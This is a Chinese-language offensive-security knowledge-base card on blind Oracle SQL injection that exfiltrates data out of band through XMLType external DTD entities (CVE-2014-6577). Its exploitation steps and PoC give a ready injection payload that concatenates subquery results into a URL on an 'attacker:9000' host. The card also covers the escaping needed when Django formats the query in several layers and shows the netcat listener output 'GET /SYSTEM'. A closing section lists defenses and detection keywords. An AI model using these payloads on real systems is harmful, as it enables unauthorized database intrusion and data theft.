---
id: web-generic-sqli-oracle-xxe-xmltype-oob-exfil
title: Oracle SQL 注入无回显外带：XMLType 外部 DTD 实体触发数据库 HTTP 请求，子查询结果拼进 URL（CVE-2014-6577）
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-xxe-xmltype-oob-exfil
tags:
- sqli
- oracle
- xxe
- oob
- xmltype
- extractvalue
- dtd
- blind
- cve-2014-6577
cve:
- CVE-2014-6577
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1207
  verified_at: '2026-12-14T02:34:00+08:00'
  notes: 已对照原文全文及图片核对：三层百分号转义、XMLType外带payload与nc回显GET /SYSTEM一致；与报错注入函数集卡为不同通道，非重复
url: /docs/web/generic/sqli/web-generic-sqli-oracle-xxe-xmltype-oob-exfil/
draft: false
kb_aliases:
- Oracle XXE 注入
- XMLType XXE
- extractvalue xmltype 外带
- Oracle DTD 实体外带
- Oracle 盲注外带
- CVE-2014-6577
---

## 一句话结论

Oracle 注入点无回显时，可以在 SQL 中调用 `extractvalue(xmltype('...'),'/l')`，让 XML 解析器处理带外部 DTD 实体的文档：`<!ENTITY % remote SYSTEM "http://攻击者/'||(子查询)||'">` 会使数据库主动向攻击者发起 HTTP 请求，子查询结果被拼在 URL 路径里带出，形成一条不依赖回显与报错信息的取数通道（原文对应 Oracle XML 解析器 XXE，CVE-2014-6577）。

## 原理

- `XMLType` 在构造/解析 XML 文档时支持 DTD；文档中的参数实体声明 `<!ENTITY % remote SYSTEM "http://...">` 加引用 `%remote;` 会触发外部实体解析，Oracle XML 解析器按 SYSTEM 标识符发起网络请求获取实体内容。受影响版本未禁用外部实体解析（CVE-2014-6577），请求就会从数据库服务器发出。
- `extractvalue` 的作用只是强制 `xmltype(...)` 在 SQL 求值阶段被解析：即使 XPath 表达式无效、查询随后报错，DTD 解析与外部请求已经发生，因此注入结果不需要回显。
- 把子查询与 URL 字符串用 `||` 拼接：`'http://attacker:9000/'||(SELECT user FROM dual)||''`，数据库取数后拼进 SYSTEM 的 URL 再发起请求，攻击者在监听端看到请求路径即数据本身。
- 与 `utl_http.request`/`HTTPURITYPE` 外带的区别：XXE 走 XML 解析器，不需要账号对 `utl_http` 等网络包有执行权限，只要 SQL 可执行、`XMLType`/`extractvalue` 可用且数据库能出网。
- **多层格式化转义**：若注入的 SQL 文本在到达数据库前经过多层 `%` 格式化（如 Django ORM 的模板拼接），payload 里每个字面 `%` 都要按层数翻倍。原文链路经过三次 `%` 跳转，DTD 里的 `%` 必须写成 `%%%%`；URL 编码后即 `%25%25%25%25`。这是该手法在 ORM 场景下最容易失败的一步。

## 触发条件

- 存在可执行 SQL 的 Oracle 注入点（报错、布尔、联合任一形态确认可用即可）。
- 数据库服务器到攻击者主机网络可达（能发起 HTTP 请求）；目标监听端口可写数据。
- 账号可调用 `XMLType` 与 `extractvalue`（内置类型/函数，通常可用）。
- 目标 Oracle 版本存在 XML 外部实体解析问题（原文称 Django 2.0+ 支持的 Oracle 12+ 可尝试该 XXE，对应 CVE-2014-6577；具体版本以漏洞公告为准）。
- SQL 文本经过 `%`/`format` 类模板拼接时，payload 中的 `%` 已按层数正确转义。

## 利用步骤

1. 确认注入点可执行任意 SQL 表达式（先用 `OR 1=1`、报错函数等验证）。
2. 在攻击机监听：`nc -l 9000`。
3. 在注入位置拼入 XMLType 外带表达式，先带出 `user` 验证链路：`extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://<攻击者>:9000/'||(SELECT user FROM dual)||'"> %remote;]>'),'/l')`。
4. 观察监听端：收到 `GET /SYSTEM HTTP/1.0` 即成功，路径即 `user` 的值；随后把子查询替换为表名、列名、数据行（可加 `rownum` 逐行取）。
5. 数据含 URL 非法字符时，用 `utl_url.escape`/十六进制编码包装子查询，或在 SQL 侧分段外带。
6. 若目标是 ORM 等模板链路，先按模板层数把 `%` 写成 `%%%%`（URL 编码 `%25%25%25%25`）再发送。

## PoC

注入参数（URL 解码后，Django 三层 `%` 格式化场景）：

```text
20) = 1 OR (select extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://attacker:9000/'||(SELECT user from dual)||'"> %remote;]>'),'/l') from dual) is not null OR (1+1
```

同一 payload 在 URL 中需把每个 `%` 写成 `%25%25%25%25`，并用 `%20`、`%3C` 等对空格与尖括号编码后发送。

监听端观察到的请求（原文实测）：

```text
GET /SYSTEM HTTP/1.0
Host: docker.for.mac.host.internal
Content-Type: text/plain; charset=utf-8
```

路径 `/SYSTEM` 即 `SELECT user FROM dual` 的返回值，证明数据经外部实体 URL 带出。

## 变体与关联

- 变体：同一注入点有报错回显时改用报错注入更简单（`utl_inaddr.get_host_name((SELECT ...))` 等，见 [[web-generic-sqli-oracle-error-functions-compendium]]）。
- 变体：`utl_http.request`、`HTTPURITYPE(...).getclob()` 也能发起 HTTP 外带，但需要网络包执行权限，见 [[web-generic-sqli-oracle-utl-http-httpuritype-oob]]。
- 关联：[[web-python-framework-django-gis-tolerance-oracle-sqli]]——原文就是在该 Django GIS tolerance 注入点上演示本手法；`%%%%` 转义要求即来自 Django 的 `%` 模板链。
- 边界：数据库不能出网（egress 过滤）时不成立；XML 解析器禁用外部实体（后续版本/加固）时不成立；仅验证了数据外带，原文环境（容器 Oracle 未配 JAVA）未验证命令执行，不要据此推断 RCE。

## 检测与防御

- 防御：SQL 参数化，消除注入点本身；数据库层禁用 XML 外部实体解析（如适用补丁/配置），升级到修复 XML 解析器 XXE 的 Oracle 版本。
- 加固：数据库服务器出网限制（只允许必要的白名单目标），阻断数据库到互联网/内网任意主机的 HTTP；回收不必要的网络包执行权限。
- 检测：请求参数中出现 `xmltype`、`extractvalue`、`DOCTYPE`、`ENTITY`、`SYSTEM`、外部 URL 等特征；数据库主机出现异常出站 HTTP 请求（尤其 URL 路径含 `SELECT`、用户名等敏感串）；WAF 覆盖 XML 实体注入关键字组合。
- 响应：发现外带请求后按数据泄露事件处置，轮换数据库凭据并审计注入点所在业务代码。
